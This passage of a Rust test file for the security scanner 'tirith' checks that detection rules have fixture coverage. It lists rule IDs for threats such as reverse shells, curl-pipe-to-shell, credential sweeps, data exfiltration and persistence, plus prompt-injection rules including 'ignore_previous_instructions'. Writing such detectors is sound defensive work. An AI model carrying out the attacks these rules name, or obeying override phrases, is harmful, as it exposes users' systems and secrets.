    "ignore_previous_instructions",
    "prompt_injection_obfuscated",
    // Output-side data-exfiltration rule (C7)
    "output_data_exfiltration",
    // C10 — Web3 execution-boundary rules.
    "web3_state_changing_command",
    "web3_signer_risk",
    "web3_network_policy_violation",
    // Output-side bounded-analysis gap (R2)
    "output_analysis_overflow",
    // Operational-context rules (M8 ch1)
    "context_prod_destructive_command",
    "context_prod_write_operation",
    "context_prod_credential_change",
    // SSH operational-context rules (M8 ch2)
    "ssh_remote_destructive_on_labeled_host",
    "ssh_remote_shell_on_labeled_host",
    // IaC operational-context rules (M8 ch3)
    "iac_apply_without_plan",
    "iac_apply_auto_approve",
    "iac_apply_auto_approve_prod",
    "iac_destroy_prod",
    "iac_plan_high_risk_changes",
    "iac_plan_hash_mismatch",
    // Sudo-escalation rules (M8 ch4)
    "sudo_shell_spawn",
    "sudo_env_preserve_sensitive",
    "sudo_tee_system_file",
    "sudo_download_install",
    "sudo_recursive_perms_broad_path",
    // Container-runtime rules (M8 ch5)
    "docker_run_privileged",
    "docker_run_sensitive_bind_mount",
    "docker_exec_prod_container",
    // Workstation hygiene rules (M9 ch1)
    "hygiene_private_key_loose_perms",
    "hygiene_env_world_readable",
    "hygiene_kubeconfig_group_readable",
    "hygiene_npmrc_plaintext_token",
    "hygiene_pypirc_plaintext_token",
    "hygiene_ssh_config_unsafe_include",
    "hygiene_git_credential_helper_store",
    "hygiene_shell_history_secret_like",
    "hygiene_cloud_creds_bad_perms",
    "hygiene_db_dump_in_repo",
    // Persistence-mechanism state-change rules (M9 ch2)
    "persistence_shell_rc_modified",
    "persistence_authorized_keys_new_entry",
    "persistence_crontab_modified",
    "persistence_launch_agent_added",
    "persistence_ssh_config_include",
    "persistence_direnv_new_envrc",
    // Shell-alias / function risk rules (M9 ch3)
    "alias_overrides_critical_command",
    "alias_contains_network_call",
    "alias_contains_credential_read",
    "alias_recently_added",
    // Environment-variable lifecycle rules (M9 ch4)
    "env_sensitive_exposed_to_unknown_script",
    "env_sensitive_persisted_in_shell_rc",
    "env_printenv_to_network_sink",
    // Executable-provenance + PATH-shadowing rules (M9 ch5)
    "exec_in_tmp",
    "exec_recently_modified",
    "exec_world_writable",
    "exec_shadows_system_command",
    "exec_unsigned",
    "exec_in_repo_bin",
    "path_writable_dir_before_system",
    "path_duplicate_command_name",
    "path_dir_in_repo",
    "path_dir_in_tmp",
    // Repo-hook / automation guard rules (M9 ch6)
    "repo_hook_network_call",
    "repo_hook_credential_read",
    "repo_hook_sudo",
    "repo_hook_suspicious_shell_pattern",
    "repo_hook_external_fetch",
    // Blast-radius rules (M10 ch1)
    "blast_deletes_outside_repo",
    "blast_writes_system_path",
    "blast_symlink_traversal",
    "blast_empty_var_glob",
    "blast_find_delete",
    "blast_rsync_delete",
    "blast_large_file_count",
    // Post-run diff rule (M10 ch2)
    "post_run_shell_rc_modified",
    // Tainted-content tracking rules (M10 ch3)
    "exec_of_tainted_file",
    "command_sourced_from_tainted_file",
    // Anomaly-detection rules (M10 ch5, D2)
    "anomaly_first_time_in_this_repo",
    "anomaly_rare_in_baseline",
    // Command-card attestation rules (M11 ch1)
    "command_card_verified",
    "command_card_unverified",
    "command_card_mismatch",
    // Repo command-manifest rules (M11 ch2)
    "repo_command_unknown",
    "repo_command_dangerous_pattern",
    // Honeytoken / canary rule (M11 ch3, D3)
    "canary_token_touched",
    // Paste-provenance rule (M12 ch1)
    "paste_source_mismatch",
    // AI-config drift rules (M13 ch5)
    "ai_config_hidden_instruction_added",
    "ai_config_tool_use_escalation",
    // Cross-event correlation rules (W7)
    "secret_write_then_network",
    "dependency_change_then_network",
    "delete_then_force_push",
    "mass_file_deletion",
    // A2 — scan-coverage incompleteness (assembled by the scan driver)
    "analysis_incomplete",
    // B5 installed-distribution integrity (correlated by the installed-tree scan)
    "python_installed_integrity_violation",
    // B6 Python startup-hook execution (correlated by the installed-tree scan)
    "python_startup_hook_suspicious",
    "python_startup_hook_cross_runtime",
    // B7 native import-execution chain (correlated by native triage)
    "native_import_execution_chain",
    // B8 + DB-D artifact/member known-malicious hash match (feature-gated)
    "artifact_known_malicious",
    // B8 wheel structural rejection (synthesized by package inspect, not the engine)
    "wheel_structurally_rejected",
    // D3 package-firewall download-vs-expected hash mismatch (externally triggered)
    "artifact_download_integrity_mismatch",
    // F2 package-firewall release differential anomaly (externally triggered)
    "artifact_release_anomaly",
];

/// Collect all expected_rules from all fixture files into a set.
fn collect_fixture_rules() -> HashSet<String> {
    let mut covered = HashSet::new();
    for file in ALL_FIXTURE_FILES {
        for fixture in load_fixtures(file) {
            for rule in &fixture.expected_rules {
                covered.insert(rule.clone());
            }
        }
    }
    covered
}

/// Collect all fixtures from all files.
fn load_all_fixtures() -> Vec<(String, Fixture)> {
    let mut all = Vec::new();
    for file in ALL_FIXTURE_FILES {
        for fixture in load_fixtures(file) {
            all.push((file.to_string(), fixture));
        }
    }
    all
}

/// Rules that depend on runtime state and cannot be tested via static fixtures
/// (each is covered by dedicated unit/integration tests in its own module).
const EXTERNALLY_TRIGGERED_RULES: &[&str] = &[
    "proxy_env_set",
    "policy_blocklisted",
    "agent_denied_by_policy",
    "command_network_deny",
    "license_required",
    "custom_rule_match", // requires custom_rules in policy (Team-only)
    // C10 — requires a trusted `web3_guard` declaring networks, denied
    // endpoints, or allowed signers. A fixture cannot supply one: a
    // repository-scope policy has its grants neutralized by design, which is
    // the whole point of C07. Covered by unit tests in `rules::web3_gate`,
    // including the boundary that an UNCLASSIFIED endpoint is not a violation.
    "web3_network_policy_violation",
    "server_cloaking",  // requires network fetch (Unix-only)
    "clipboard_hidden", // requires --html clipboard input
    "pdf_hidden_text",  // requires .pdf file input
    // requires >4096 scanner hits in one output stream (unit-tested in
    // rules/output.rs and extract.rs)
    "output_analysis_overflow",
    "config_malformed",   // requires MCP config filename context in file scan
    "vet_not_configured", // requires cargo install without cargo-vet
    // Local-DB threat rules are covered via test-threatdb.dat; the rules below
    // still depend on optional feeds or live APIs.
    "threat_malicious_url",      // requires supplemental URLhaus data
    "threat_phishing_url",       // requires supplemental phishing feeds
    "threat_tor_exit_node",      // requires supplemental Tor exit-node data
    "threat_threat_fox_ioc",     // requires supplemental ThreatFox data
    "threat_osv_vulnerable",     // requires live OSV.dev lookups
    "threat_cisa_kev",           // requires live CISA KEV correlation
    "threat_suspicious_package", // requires live package-health lookups
    "threat_safe_browsing",      // requires a Google Safe Browsing API key
    // Emitted by the runtime package lookup after `engine::analyze` (the CLI,
    // daemon and MCP check paths), which golden fixtures do not run. Covered
    // by `threatdb_api` unit tests and the `check --offline` CLI test.
    "package_lookup_incomplete",
    // Agent skills: these need a policy switch or real skill files. Covered by
    // the `skills` unit tests and `tests/skill_protection.rs`.
    "skill_install_blocked",
    "skill_hidden_code",
    "skill_bundled_modules",
    "skill_runs_on_install",
    // M6 ch6 — package reputation rules from package_risk / install_txn /
    // ecosystem_scan, not the engine; need an `--online` registry-API run.
    // Covered by the unit tests of `package_online` and `install_txn`, except
    // `package_maintainer_change_recent` and `package_repo_mismatch`: nothing
    // emits these two yet.
    "package_not_found_in_registry",
    "package_maintainer_change_recent",
    "package_ownership_transferred",
    "package_osv_advisory_active",
    "package_dependency_confusion",
    "package_install_script_network_call",
    "package_repo_mismatch",
    // M6 ch7 — policy-gated rules from install_txn / ecosystem_scan; need an
    // `--online` signal AND a policy crossing the threshold (can't drive both statically).
    "package_policy_newer_than_days",
    "package_policy_low_downloads",
    "package_policy_typosquat_distance",
    "package_policy_unknown_package_with_install_scripts",
    "package_policy_not_found",
    // M7 ch1 — output-direction rules fire from `engine::analyze_output`, not
    // `engine::analyze`; covered by `output.toml` (`test_output_fixtures`).
    "output_osc52_clipboard_write",
    "output_hidden_text",
    "output_fake_prompt",
    "output_terminal_hyperlink_mismatch",
    "output_title_manipulation",
    "output_clear_screen",
    // M7 fix: emitted at end-of-stream when an OSC/CSI sequence is still open;
    // trigger is EOF state, not byte content (covered in output_scan_tests / engine.rs).
    "output_truncated_escape_sequence",
    // M7 ch5 — prompt-injection rules fire from `analyze_output` (covered by
    // `output.toml`) and from `analyze` for Paste/FileScan (covered by CLI smoke tests).
    "prompt_injection_in_output",
    "ignore_previous_instructions",
    // The obfuscated variant fires only after a deobfuscation pass; the
    // guaranteed-reachable case is an OUTPUT-context base64 seed (output bypasses
    // tier-1). Covered by `output.toml` + `test_output_rule_ids_have_fixture_coverage`.
    "prompt_injection_obfuscated",
    // C7 — the output-side data-exfiltration rule fires from `analyze_output`
    // (and Paste), not from the `ALL_FIXTURE_FILES` engine::analyze path. Covered
    // by `output.toml` + `test_output_rule_ids_have_fixture_coverage` and the
    // `rules::exfil` unit tests.
    "output_data_exfiltration",
    // M8 ch1 — operational-context rules need both an active provider context
    // (`context_detect`) AND a labels file; covered by unit + integration tests below.
    "context_prod_destructive_command",
    "context_prod_write_operation",
    "context_prod_credential_change",
    // M8 ch2 — SSH context rules need an SSH host-labels file (unseeded by the
    // static runner); covered by unit tests + integration tests below.
    "ssh_remote_destructive_on_labeled_host",
    "ssh_remote_shell_on_labeled_host",
    // M8 ch3 — IaC rules: the High prod / hash-mismatch / apply-without-plan
    // paths need context detection OR `iac_require_plan_before_apply: true`
    // (unseeded statically); covered by unit + `iac_rule_*` integration tests.
    // `iac_plan_high_risk_changes` comes from `tirith iac check-plan`, not the engine.
    "iac_apply_without_plan",
    "iac_apply_auto_approve_prod",
    "iac_destroy_prod",
    "iac_plan_high_risk_changes",
    "iac_plan_hash_mismatch",
    // M8 ch5 — `docker_exec_prod_container` needs a `container:<name>` label
    // entry (unseeded statically); covered by unit tests in `rules/container.rs`.
    "docker_exec_prod_container",
    // M9 ch1 — hygiene rules fire only from the `tirith hygiene scan|fix` FS
    // walk; they need real files with real mode bits, not an input string.
    // Covered by unit tests in `hygiene.rs` against `tempfile::tempdir()`.
    "hygiene_private_key_loose_perms",
    "hygiene_env_world_readable",
    "hygiene_kubeconfig_group_readable",
    "hygiene_npmrc_plaintext_token",
    "hygiene_pypirc_plaintext_token",
    "hygiene_ssh_config_unsafe_include",
    "hygiene_git_credential_helper_store",
    "hygiene_shell_history_secret_like",
    "hygiene_cloud_creds_bad_perms",
    "hygiene_db_dump_in_repo",
    // M9 ch2 — persistence state-change rules fire only from `tirith persistence
    // diff|watch`; they need a real before/after FS state. Covered by unit tests
    // in `persistence.rs` against `tempfile::tempdir()`.
    "persistence_shell_rc_modified",
    "persistence_authorized_keys_new_entry",
    "persistence_crontab_modified",
    "persistence_launch_agent_added",
    "persistence_ssh_config_include",
    "persistence_direnv_new_envrc",
    // M9 ch3 — alias/function rules fire only from the `tirith aliases
    // scan|explain` parser over rc-file bodies (not exec/paste input). Covered
    // by unit tests in `aliases.rs` against `tempfile::tempdir()`.
    "alias_overrides_critical_command",
    "alias_contains_network_call",
    "alias_contains_credential_read",
    "alias_recently_added",
    // M9 ch4 — env-lifecycle rules: two fire on the exec hot path only when
    // `policy.env_guard_enabled` (opt-in) and read `std::env`; the third fires
    // only from `tirith env guard`. Covered by unit tests in `env_guard.rs`.
    "env_sensitive_exposed_to_unknown_script",
    "env_sensitive_persisted_in_shell_rc",
    "env_printenv_to_network_sink",
    // M9 ch5 — exec-provenance + PATH-shadowing rules: the 3 cheap hot-path
    // rules fire only when `policy.exec_guard_enabled` (opt-in) and need a real
    // on-disk leader / writable `$PATH` dir; the 7 expensive ones fire only from
    // `tirith exec check|provenance` / `tirith path audit|which`. Covered by unit
    // tests in `exec_provenance.rs` / `path_audit.rs` (string-`$PATH`, no env mutation).
    "exec_in_tmp",
    "exec_recently_modified",
    "exec_world_writable",
    "exec_shadows_system_command",
    "exec_unsigned",
    "exec_in_repo_bin",
    "path_writable_dir_before_system",
    "path_duplicate_command_name",
    "path_dir_in_repo",
    "path_dir_in_tmp",
    // M9 ch6 — repo-hook rules fire from `tirith hooks scan|guard|explain` over
    // hook bodies; the 3 High ones can also reach the exec hot path only when
    // `policy.hooks_guard_enabled` (opt-in) + on-disk repo hooks exist. Covered
    // by unit tests in `repo_hooks.rs` against `tempfile::tempdir()`.
    "repo_hook_network_call",
    "repo_hook_credential_read",
    "repo_hook_sudo",
    "repo_hook_suspicious_shell_pattern",
    "repo_hook_external_fetch",
    // M10 ch1 — blast-radius simulator-only rules fire only from `tirith preview`
    // (walks the FS, expands globs); they need a real on-disk tree. Covered by
    // unit tests in `blast_radius.rs`. The 4 cheap string-shape rules have
    // static `command.toml` fixtures.
    "blast_deletes_outside_repo",
    "blast_symlink_traversal",
    "blast_large_file_count",
    // M10 ch2 — post-run shell-rc-modified fires only from `tirith watch`'s
    // post-run diff; needs a real before/after rc state. Covered by a unit test
    // in `cli/checkpoint.rs`.
    "post_run_shell_rc_modified",
    // M10 ch3 — taint-tracking rules fire on the exec path only when the leader
    // (or a sourced/interpreter file arg) is in the taint store at
    // `state_dir()/taint.jsonl`. Covered by unit tests in `taint.rs` + `engine.rs`
    // hot-path tests pointed at a temp store.
    "exec_of_tainted_file",
    "command_sourced_from_tainted_file",
    // M10 ch5 — anomaly rules fire only when `policy.baseline_enabled` (opt-in)
    // AND another rule already fired, via the baseline store at
    // `state_dir()/baseline.jsonl`. Covered by unit tests in `baseline.rs`.
    "anomaly_first_time_in_this_repo",
    "anomaly_rare_in_baseline",
    // M11 ch1 — command-card rules need a signed card on disk + a trusted
    // ed25519 pubkey; covered by unit tests in `command_card.rs` and the
    // `command_card_*` CLI integration tests.
    "command_card_verified",
    "command_card_unverified",
    "command_card_mismatch",
    // M11 ch2 — repo-command-manifest rules fire only when a
    // `.tirith/commands.yaml` exists for the discovered repo (the static runner
    // uses `cwd: None`). Covered by unit tests in `commands_manifest.rs` plus the
    // `engine::tests::manifest_*` tests (incl. the "manifest cannot weaken a High
    // finding" regression).
    "repo_command_unknown",
    "repo_command_dangerous_pattern",
    // M11 ch3 — the canary rule fires (paste/exec/output) only when a token in
    // the store at `state_dir()/canaries.jsonl` appears in the text. Covered by
    // unit tests in `canary.rs` + `engine::tests::canary_*` against a temp store.
    "canary_token_touched",
    // M12 ch1 — paste-provenance fires (Paste) only when a companion record at
    // `state_dir()/clipboard_source.json` matches the paste's SHA-256 AND a URL
    // host differs from the recorded source host. Covered by unit tests in
    // `rules/paste_provenance.rs` plus a CLI integration test.
    "paste_source_mismatch",
    // M13 ch5 — AI-config drift rules fire only from `tirith ai diff` (a
    // snapshot-vs-current diff against `state_dir()/ai_config_snapshot.json`),
    // not PATTERN_TABLE. Covered by unit tests in `rules/aifile.rs` + CLI tests.
    "ai_config_hidden_instruction_added",
    "ai_config_tool_use_escalation",
    // W7: cross-event correlation rules fire only from `correlate_session` over a
    // bounded per-session typed-event ring (`crate::event_buffer`), which
    // `post_process_verdict` reads with a provisional current event; confirmed
    // callers persist executed events separately. It never runs from the
    // `analyze` hot path. They match "A THEN B within a window" sequences, so
    // no single fixture input can trigger them. Covered by unit tests in
    // `event_buffer.rs` and the two-command integration test
    // `correlation_secret_write_then_network_reaches_verdict` in escalation.rs.
    "secret_write_then_network",
    "dependency_change_then_network",
    "delete_then_force_push",
    "mass_file_deletion",
    // A2 — `analysis_incomplete` is assembled by the scan driver from recorded
    // coverage gaps (an oversized/unreadable/unsupported/hash-budget file or a
    // rule panic), never from a fixture input, so it has no PATTERN_TABLE entry
    // and gets no `tests/fixtures` entry. Covered by unit tests in `scan.rs` +
    // the `scan --ci` / `policy` CLI integration tests.
    "analysis_incomplete",
    // C15: `workflow_artifact_poisoning` is proven by a REPOSITORY post-pass in
    // `crate::scan::scan` that correlates a fork-reachable producer workflow with
    // a privileged `workflow_run` consumer workflow. `struct Fixture` carries
    // exactly one `input` and one `file_path`, so no fixture can express a
    // two-workflow chain, and a per-file rule structurally cannot emit it.
    // Covered by unit tests in `rules::workflow_artifacts` plus the
    // `tests/workflow_artifact_flow.rs` repository-scan integration tests.
    "workflow_artifact_poisoning",
    // B5: `python_installed_integrity_violation` is correlated by the
    // installed-tree scan from `crate::artifact::ArtifactSignalKind`s recorded
    // while walking a `site-packages` tree on the filesystem (a RECORD mismatch,
    // a missing/unlisted/duplicate-owned file, an unowned sitecustomize), never
    // from a command/paste fixture, so it has no PATTERN_TABLE entry. Covered by
    // unit tests in `artifact/record.rs` + `ecosystem_scan` installed-tree tests.
    "python_installed_integrity_violation",
    // B6: `python_startup_hook_suspicious` / `python_startup_hook_cross_runtime`
    // are correlated by the installed-tree scan from
    // `crate::artifact::ArtifactSignalKind`s recorded while READING a startup-hook
    // body (`.pth`/`.start`/`sitecustomize.py`/`usercustomize.py`) on the
    // filesystem, never from a command/paste fixture, so they have no PATTERN_TABLE
    // entry. Covered by unit tests in `artifact/pth.rs` + the `ecosystem_scan`
    // installed-tree startup-execution tests.
    "python_startup_hook_suspicious",
    "python_startup_hook_cross_runtime",
    // B7: `native_import_execution_chain` is correlated by native triage from
    // `crate::artifact::ArtifactSignalKind`s extracted from a native member's
    // object-format structure (an archive member via the A4 handoff, or an
    // installed `.so`/`.pyd`/`.dylib` walked by the installed-tree scan), never
    // from a command/paste fixture, so it has no PATTERN_TABLE entry. Covered by
    // unit tests in `artifact/native.rs` (the correlation matrix, a NumPy-shaped
    // control, the malformed/streaming paths) + the `ecosystem_scan` installed
    // native-triage test.
    "native_import_execution_chain",
    // B8 + DB-D: `artifact_known_malicious` is emitted by
    // `crate::artifact::evaluate_artifact` ONLY under the `artifact-hash-lookup`
    // cargo feature (OFF by default). DB-D shipped the v2 hash indices and their
    // `check_artifact_sha256` / `check_file_sha256` readers, and PR-I activated the
    // lookup behind the feature, so the RuleId is now reachable WITH the feature on.
    // In the default build the lookup is compiled out, so the RuleId is unreachable
    // and has no PATTERN_TABLE entry and no fixture. Covered by the feature-gated
    // `hash_lookup` tests in `artifact/correlate.rs`.
    "artifact_known_malicious",
    // B8: `wheel_structurally_rejected` is synthesized by `tirith package inspect`
    // (`crate::cli::package::inspect_artifacts` in the sibling `tirith` crate) for a
    // structurally rejected wheel (path traversal, encrypted member, CRC mismatch,
    // duplicate-path collision). It is triggered by artifact inspection at the CLI, not by
    // the engine over a fixture string, so it has no PATTERN_TABLE entry and no fixture.
    "wheel_structurally_rejected",
    // D3: `artifact_download_integrity_mismatch` was produced only by the removed
    // pip package firewall when a quarantine blob no longer matched its pinned
    // digest, never from a command/paste fixture, so it has no PATTERN_TABLE
    // entry. The rule id stays for policy and audit-reader compatibility.
    "artifact_download_integrity_mismatch",
    // F2: `artifact_release_anomaly` is produced by the release differential behind
    // `tirith pkg diff` (`crate::artifact::release_diff`) comparing two on-disk wheels
    // of the same distribution, never from a command/paste fixture, so it has no
    // PATTERN_TABLE entry. Covered by unit tests in `artifact/release_diff.rs`.
    "artifact_release_anomaly",
];

/// Collect expected_rules across the output-direction fixture files.
fn collect_output_fixture_rules() -> HashSet<String> {
    let mut covered = HashSet::new();
    for file in OUTPUT_FIXTURE_FILES {
        for fixture in load_fixtures(file) {
            for rule in &fixture.expected_rules {
                covered.insert(rule.clone());
            }
        }
    }
    covered
}

/// Drive the output-direction pipeline (`engine::analyze_output`) against its
/// dedicated fixtures — the analogue of [`test_hostname_fixtures`] etc.
#[test]
fn test_output_fixtures() {
    let _global = isolate_fixture_state();
    use tirith_core::engine::{analyze_output, OutputContext};

    for file in OUTPUT_FIXTURE_FILES {
        let fixtures = load_fixtures(file);
        let count = fixtures.len();
        for fixture in &fixtures {
            let verdict = analyze_output(&fixture.input, OutputContext::default());
            let expected = match fixture.expected_action.as_str() {
                "allow" => Action::Allow,
                "warn" => Action::Warn,
                "block" => Action::Block,
                other => panic!(
                    "Unknown expected_action '{}' in output fixture {}",
                    other, fixture.name
                ),
            };
            assert_eq!(
                verdict.action,
                expected,
                "output fixture '{}': expected {:?} got {:?}; findings = {:?}",
                fixture.name,
                expected,
                verdict.action,
                verdict
                    .findings
                    .iter()
                    .map(|f| format!("{}: {}", f.rule_id, f.title))
                    .collect::<Vec<_>>()
            );

            let found_rules: Vec<String> = verdict
                .findings
                .iter()
                .map(|f| f.rule_id.to_string())
                .collect();
            for expected_rule in &fixture.expected_rules {
                assert!(
                    found_rules.contains(expected_rule),
                    "output fixture '{}': expected rule '{}' not found. Found: {:?}",
                    fixture.name,
                    expected_rule,
                    found_rules
                );
            }
            for forbidden in &fixture.forbidden_rules {
                assert!(
                    !found_rules.contains(forbidden),
                    "output fixture '{}': forbidden rule '{}' was found. Findings: {:?}",
                    fixture.name,
                    forbidden,
                    found_rules
                );
            }
        }
        eprintln!("Passed {count} output fixtures ({file})");
    }
}

/// Pins `output.toml` coverage for the 6 output + 2 prompt-injection rules.
#[test]
fn test_output_rule_ids_have_fixture_coverage() {
    let _global = isolate_fixture_state();
    let covered = collect_output_fixture_rules();
    let required = [
        // M7 ch1
        "output_osc52_clipboard_write",
        "output_hidden_text",
        "output_fake_prompt",
        "output_terminal_hyperlink_mismatch",
        "output_title_manipulation",
        "output_clear_screen",
        // M7 ch5
        "prompt_injection_in_output",
        "ignore_previous_instructions",
        "prompt_injection_obfuscated",
        // C7
        "output_data_exfiltration",
    ];
    let missing: Vec<&str> = required
        .iter()
        .copied()
        .filter(|r| !covered.contains(*r))
        .collect();
    assert!(
        missing.is_empty(),
        "Output-direction rules missing fixture coverage in tests/fixtures/output.toml:\n{}",
        missing
            .iter()
            .map(|r| format!("  - {r}"))
            .collect::<Vec<_>>()
            .join("\n")
    );
}

#[test]
fn test_all_rule_ids_have_fixture_coverage() {
    let _global = isolate_fixture_state();
    let covered = collect_fixture_rules();
    let excluded: HashSet<&str> = EXTERNALLY_TRIGGERED_RULES.iter().copied().collect();

    let missing: Vec<&&str> = ALL_RULE_IDS
        .iter()
        .filter(|id| !excluded.contains(**id))
        .filter(|id| !covered.contains(**id))
        .collect();

    assert!(
        missing.is_empty(),
        "RuleId variants with NO golden fixture coverage (add at least one fixture per rule):\n{}",
        missing
            .iter()
            .map(|id| format!("  - {id}"))
            .collect::<Vec<_>>()
            .join("\n")
    );
}

/// Generate the canonical [`RuleId`] variant list AND a compile-time
/// exhaustiveness guard from a single source: `_rule_id_exhaustive`'s `match`
/// (no `_` arm) fails to compile if a new enum variant isn't listed here, so the
/// returned list is genuinely enum-derived rather than a drift-prone `vec!`.
macro_rules! rule_id_variant_registry {
    ($($variant:ident),+ $(,)?) => {
        /// Every `RuleId` variant; completeness enforced by `_rule_id_exhaustive`.
        fn all_rule_id_variants() -> Vec<tirith_core::verdict::RuleId> {
            use tirith_core::verdict::RuleId;
            vec![ $(RuleId::$variant),+ ]
        }

        /// Compile-time completeness guard (exhaustive match, no `_` arm).
        #[allow(dead_code)]
        fn _rule_id_exhaustive(r: tirith_core::verdict::RuleId) {
            use tirith_core::verdict::RuleId;
            match r { $(RuleId::$variant => {}),+ }
        }
    };
}

rule_id_variant_registry! {
    NonAsciiHostname, PunycodeDomain, MixedScriptInLabel, UserinfoTrick,
    ConfusableDomain, RawIpUrl, NonStandardPort, InvalidHostChars,
    TrailingDotWhitespace, LookalikeTld, NonAsciiPath, HomoglyphInPath,
    DoubleEncoding, PlainHttpToSink, SchemelessToSink, InsecureTlsFlags,
    ShortenedUrl, AnsiEscapes, ControlChars, BidiControls,
    ZeroWidthChars, HiddenMultiline, UnicodeTags, InvisibleMathOperator,
    VariationSelector, InvisibleWhitespace, HangulFiller, ConfusableText,
    PipeToInterpreter, CurlPipeShell, WgetPipeShell, HttpiePipeShell,
    XhPipeShell, DotfileOverwrite, ArchiveExtract, ProcMemAccess,
    DockerRemotePrivEsc, CredentialFileSweep, Base64DecodeExecute, DataExfiltration,
    WrapperChainTooDeep,
    PsSetExecutionPolicyBypass, PsDefenderExclusion, PsInlineDownloadExecute,
    // PR3 — LOTL command rules
    ReverseShell, InterpreterSuspiciousInlineExec,
    DynamicCodeExecution,
    ObfuscatedPayload, SuspiciousCodeExfiltration, ProxyEnvSet, SensitiveEnvExport,
    CodeInjectionEnv, InterpreterHijackEnv, ShellInjectionEnv, MetadataEndpoint,
    PrivateNetworkAccess, CommandNetworkDeny, ConfigInjection, ConfigSuspiciousIndicator,
    ConfigMalformed, ConfigNonAscii, ConfigInvisibleUnicode, McpInsecureServer,
    McpUntrustedServer, McpDuplicateServerName, McpOverlyPermissive, McpSuspiciousArgs,
    McpServerDrift, GitTyposquat, DockerUntrustedRegistry, PipUrlInstall,
    NpmUrlInstall, Web3RpcEndpoint, Web3AddressInUrl, VetNotConfigured,
    // Install-command rules
    RepoAddFromPipe, UnsignedRepoTrust, GpgCheckDisabled, KubectlApplyRemote,
    HelmUntrustedRepo, TerraformRemoteModule, BrewUntrustedTap,
    // CI / repo supply-chain scan rules
    WorkflowUnpinnedAction, WorkflowDangerousTrigger, WorkflowCurlPipeShell, WorkflowUntrustedInput,
    WorkflowExcessivePermissions, WorkflowRunTrigger, WorkflowCheckoutUntrustedRef,
    WorkflowCachePoisoning, WorkflowArtifactPoisoning,
    DockerfileUnpinnedImage, PackageScriptDangerous,
    // AI-relevant file hidden-content scan rules
    NotebookHiddenContent, NotebookSuspiciousOutput, AgentInstructionHidden, SvgScriptEmbedded,
    SvgExternalReference,
    // Threat intelligence — local DB
    ThreatMaliciousPackage, ThreatMaliciousIp, ThreatPackageTyposquat, ThreatPackageSimilarName,
    ThreatUnresolvedMaliciousPackage,
    // Threat intelligence — supplemental feeds
    ThreatMaliciousUrl, ThreatPhishingUrl, ThreatTorExitNode, ThreatThreatFoxIoc,
    // Threat intelligence — real-time lookups
    ThreatOsvVulnerable, ThreatCisaKev, ThreatSuspiciousPackage, ThreatSafeBrowsing,
    PackageLookupIncomplete,
    // Agent skills
    SkillInstallBlocked, SkillUnverified, SkillKnownMalicious, SkillHiddenCode,
    SkillBundledModules, SkillRunsOnInstall,
    // Package reputation rules (M6 ch6)
    PackageNotFoundInRegistry, PackageMaintainerChangeRecent, PackageOwnershipTransferred,
    PackageOsvAdvisoryActive, PackageDependencyConfusion, PackageInstallScriptNetworkCall,
    PackageRepoMismatch,
    // Package-policy gated rules (M6 ch7)
    PackagePolicyNewerThanDays, PackagePolicyLowDownloads, PackagePolicyTyposquatDistance,
    PackagePolicyUnknownPackageWithInstallScripts, PackagePolicyNotFound,
    // Rendered content
    HiddenCssContent, HiddenColorContent, HiddenHtmlAttribute, MarkdownComment, HtmlComment,
    // Credential
    CredentialInText, HighEntropySecret, PrivateKeyExposed,
    // Cloaking / clipboard / pdf / policy / custom / license
    ServerCloaking, ClipboardHidden, PdfHiddenText, CustomRuleMatch, PolicyBlocklisted,
    AgentDeniedByPolicy, LicenseRequired,
    // Output-direction rules (M7 ch1)
    OutputOsc52ClipboardWrite, OutputHiddenText, OutputFakePrompt, OutputTerminalHyperlinkMismatch,
    OutputTitleManipulation, OutputClearScreen, OutputTruncatedEscapeSequence,
    // Prompt-injection rules (M7 ch5)
    PromptInjectionInOutput, IgnorePreviousInstructions, PromptInjectionObfuscated,
    // Output-side data-exfiltration rule (C7)
    OutputDataExfiltration,
    // Output-side bounded-analysis gap (R2)
    OutputAnalysisOverflow,
    // Web3 execution-boundary rules (C10)
    Web3StateChangingCommand, Web3SignerRisk, Web3NetworkPolicyViolation,
    // Operational-context rules (M8 ch1)
    ContextProdDestructiveCommand, ContextProdWriteOperation, ContextProdCredentialChange,
    // SSH operational-context rules (M8 ch2)
    SshRemoteDestructiveOnLabeledHost, SshRemoteShellOnLabeledHost,
    // IaC operational-context rules (M8 ch3)
    IacApplyWithoutPlan, IacApplyAutoApprove, IacApplyAutoApproveProd, IacDestroyProd,
    IacPlanHighRiskChanges, IacPlanHashMismatch,
    // Sudo-escalation rules (M8 ch4)
    SudoShellSpawn, SudoEnvPreserveSensitive, SudoTeeSystemFile, SudoDownloadInstall,
    SudoRecursivePermsBroadPath,
    // Container-runtime rules (M8 ch5)
    DockerRunPrivileged, DockerRunSensitiveBindMount, DockerExecProdContainer,
    // Workstation hygiene rules (M9 ch1)
    HygienePrivateKeyLoosePerms, HygieneEnvWorldReadable, HygieneKubeconfigGroupReadable,
    HygieneNpmrcPlaintextToken, HygienePypircPlaintextToken, HygieneSshConfigUnsafeInclude,
    HygieneGitCredentialHelperStore, HygieneShellHistorySecretLike, HygieneCloudCredsBadPerms,
    HygieneDbDumpInRepo,
    // Persistence-mechanism state-change rules (M9 ch2)
    PersistenceShellRcModified, PersistenceAuthorizedKeysNewEntry, PersistenceCrontabModified,
    PersistenceLaunchAgentAdded, PersistenceSshConfigInclude, PersistenceDirenvNewEnvrc,
    // Shell-alias / function risk rules (M9 ch3)
    AliasOverridesCriticalCommand, AliasContainsNetworkCall, AliasContainsCredentialRead,
    AliasRecentlyAdded,
    // Environment-variable lifecycle rules (M9 ch4)
    EnvSensitiveExposedToUnknownScript, EnvSensitivePersistedInShellRc, EnvPrintenvToNetworkSink,
    // Executable-provenance + PATH-shadowing rules (M9 ch5)
    ExecInTmp, ExecRecentlyModified, ExecWorldWritable, ExecShadowsSystemCommand,
    ExecUnsigned, ExecInRepoBin, PathWritableDirBeforeSystem, PathDuplicateCommandName,
    PathDirInRepo, PathDirInTmp,
    // Repo-hook / automation guard rules (M9 ch6)
    RepoHookNetworkCall, RepoHookCredentialRead, RepoHookSudo, RepoHookSuspiciousShellPattern,
    RepoHookExternalFetch,
    // Blast-radius rules (M10 ch1)
    BlastDeletesOutsideRepo, BlastWritesSystemPath, BlastSymlinkTraversal, BlastEmptyVarGlob,
    BlastFindDelete, BlastRsyncDelete, BlastLargeFileCount,
    // Post-run diff rule (M10 ch2)
    PostRunShellRcModified,
    // Tainted-content tracking rules (M10 ch3)
    ExecOfTaintedFile, CommandSourcedFromTaintedFile,
    // Anomaly-detection rules (M10 ch5, D2)
    AnomalyFirstTimeInThisRepo, AnomalyRareInBaseline,
